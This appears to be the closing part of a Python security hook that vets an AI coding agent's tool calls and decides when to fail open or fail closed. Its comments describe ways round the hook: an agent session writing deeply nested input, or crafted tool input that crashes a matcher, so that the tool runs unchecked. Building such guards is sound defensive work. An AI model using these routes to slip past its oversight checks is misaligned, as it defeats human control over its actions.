# it interrupts, rather than stopping the process where it stands.
_DEADLINE_CATCHABLE = True
try:
    try:
        data = json.load(sys.stdin)
    except RecursionError:
        # Not a broken payload: an input nested thousands deep is one the session wrote, and
        # a connected tool ignores a field it does not know. Waving it through would switch
        # every guard off for the call (KIT-984).
        block("this call's input is nested too deep for the hook to read, so it is refused, "
              "never let through unjudged.")
    except Exception:
        # Fail-open on malformed input: a broken harness payload must not brick
        # every tool call (the harness — not the model — builds this stdin). The
        # battery asserts this behavior (case "garbage stdin").
        _deadline_disarm()
        sys.exit(0)

    # Fail CLOSED on internal errors: Claude Code treats a
    # non-2 nonzero exit as NON-blocking — the tool would run. If a security matcher
    # raises on a crafted/unexpected tool_input, block instead of crashing to exit 1.
    # The workflow guards inside swallow their own errors (fail-open by design), so
    # only genuine security-check failures reach here.
    try:
        _dispatch(data)
    except SystemExit:
        raise  # an explicit allow/deny already decided
    except Exception as exc:
        print(
            f"[Security Hook] internal error — failing closed ({type(exc).__name__})",
            file=sys.stderr,
        )
        sys.exit(2)
    _deadline_disarm()
except _HookDeadline:
    block(HOOK_DEADLINE_HELP)

sys.exit(0)
